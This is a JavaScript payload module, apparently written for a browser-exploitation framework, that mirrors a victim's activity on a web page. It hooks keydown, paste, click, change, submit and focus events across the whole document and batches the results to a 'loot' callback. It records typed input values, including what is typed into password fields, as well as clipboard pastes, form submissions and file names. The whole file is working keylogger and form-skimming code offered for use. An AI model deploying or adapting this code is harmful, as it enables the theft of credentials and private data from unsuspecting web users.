// Mirror all user input: keystrokes, clicks, form interactions
(async function(args, report) {
  var _loot = (report && report.loot) ? report.loot : report;
  var batchInterval = (args && args.batchInterval) || 1000;
  var captureKeys = args && args.captureKeys === false ? false : true;
  var captureClicks = args && args.captureClicks === false ? false : true;
  var captureForms = args && args.captureForms === false ? false : true;
  var maxBatchSize = (args && args.maxBatchSize) || 100;

  var running = true;
  var eventBuffer = [];
  var batchTimer = null;
  var totalEvents = 0;
  var listeners = [];

  function describeElement(el) {
    if (!el || el.nodeType !== 1) return null;
    var desc = { tag: el.tagName.toLowerCase() };
    if (el.id) desc.id = el.id;
    if (el.name) desc.name = el.name;
    if (el.type) desc.type = el.type;
    if (el.className && typeof el.className === 'string') {
      var cls = el.className.trim();
      if (cls && cls.length < 200) desc.class = cls;
    }
    if (el.placeholder) desc.placeholder = el.placeholder;
    if (el.tagName === 'A' && el.href) desc.href = el.href;
    if (el.tagName === 'INPUT' || el.tagName === 'TEXTAREA' || el.tagName === 'SELECT') {
      desc.formField = true;
      var form = el.closest ? el.closest('form') : null;
      if (form) {
        desc.formAction = form.action || null;
        desc.formId = form.id || null;
      }
    }
    var text = (el.textContent || '').trim();
    if (text.length > 0 && text.length < 60) desc.text = text;
    return desc;
  }

  function bufferEvent(evt) {
    if (!running) return;
    if (eventBuffer.length < maxBatchSize) {
      eventBuffer.push(evt);
    }
  }

  function flushBuffer() {
    if (eventBuffer.length === 0) return;
    var batch = eventBuffer.splice(0);
    totalEvents += batch.length;
    try {
      _loot({
        events: batch,
        count: batch.length,
        totalEvents: totalEvents,
        url: window.location.href,
        timestamp: Date.now()
      });
    } catch(_) {}
  }

  function addListener(target, event, handler, options) {
    report.listen(target, event, handler, options || false);
  }

  // Keystroke capture
  if (captureKeys) {
    addListener(document, 'keydown', function(e) {
      var entry = {
        type: 'keystroke',
        key: e.key,
        code: e.code,
        target: describeElement(e.target),
        modifiers: {
          ctrl: e.ctrlKey,
          alt: e.altKey,
          shift: e.shiftKey,
          meta: e.metaKey
        },
        timestamp: Date.now()
      };

      // Capture accumulated value for input fields
      if (e.target && (e.target.tagName === 'INPUT' || e.target.tagName === 'TEXTAREA')) {
        entry.currentValue = (e.target.value || '').substring(0, 500);
      }

      bufferEvent(entry);
    }, true);

    // Paste events
    addListener(document, 'paste', function(e) {
      var pastedText = '';
      try {
        pastedText = (e.clipboardData || window.clipboardData).getData('text');
      } catch(err) {}
      bufferEvent({
        type: 'paste',
        text: pastedText.substring(0, 1000),
        target: describeElement(e.target),
        timestamp: Date.now()
      });
    }, true);
  }

  // Click capture
  if (captureClicks) {
    addListener(document, 'click', function(e) {
      bufferEvent({
        type: 'click',
        x: e.clientX,
        y: e.clientY,
        pageX: e.pageX,
        pageY: e.pageY,
        button: e.button,
        target: describeElement(e.target),
        timestamp: Date.now()
      });
    }, true);

    // Context menu (right-click)
    addListener(document, 'contextmenu', function(e) {
      bufferEvent({
        type: 'contextmenu',
        x: e.clientX,
        y: e.clientY,
        target: describeElement(e.target),
        timestamp: Date.now()
      });
    }, true);
  }

  // Form interactions
  if (captureForms) {
    addListener(document, 'change', function(e) {
      var entry = {
        type: 'change',
        target: describeElement(e.target),
        timestamp: Date.now()
      };

      if (e.target.tagName === 'SELECT') {
        entry.value = e.target.value;
        entry.selectedText = e.target.options && e.target.selectedIndex >= 0
          ? e.target.options[e.target.selectedIndex].text : null;
      } else if (e.target.type === 'checkbox' || e.target.type === 'radio') {
        entry.checked = e.target.checked;
        entry.value = e.target.value;
      } else if (e.target.type === 'file') {
        entry.files = [];
        try {
          for (var i = 0; i < e.target.files.length; i++) {
            entry.files.push({
              name: e.target.files[i].name,
              size: e.target.files[i].size,
              type: e.target.files[i].type
            });
          }
        } catch(err) {}
      } else {
        entry.value = (e.target.value || '').substring(0, 500);
      }

      bufferEvent(entry);
    }, true);

    addListener(document, 'submit', function(e) {
      var formData = {};
      try {
        var form = e.target;
        var elements = form.elements;
        for (var i = 0; i < elements.length; i++) {
          var el = elements[i];
          if (!el.name) continue;
          if (el.type === 'password') {
            formData[el.name] = '[password: ' + (el.value || '').length + ' chars]';
          } else if (el.type === 'file') {
            formData[el.name] = '[file upload]';
          } else {
            formData[el.name] = (el.value || '').substring(0, 500);
          }
        }
      } catch(err) {}

      bufferEvent({
        type: 'submit',
        target: describeElement(e.target),
        action: e.target.action || null,
        method: e.target.method || 'GET',
        formData: formData,
        timestamp: Date.now()
      });
    }, true);

    // Focus tracking on input fields
    addListener(document, 'focus', function(e) {
      if (e.target && /^(INPUT|TEXTAREA|SELECT)$/.test(e.target.tagName)) {
        bufferEvent({
          type: 'focus',
          target: describeElement(e.target),
          timestamp: Date.now()
        });
      }
    }, true);
  }

  batchTimer = report.setInterval(flushBuffer, batchInterval);

  return {
    persistent: true,
    stop: function() {
      running = false;
      flushBuffer();
      return { totalEvents: totalEvents };
    }
  };
})
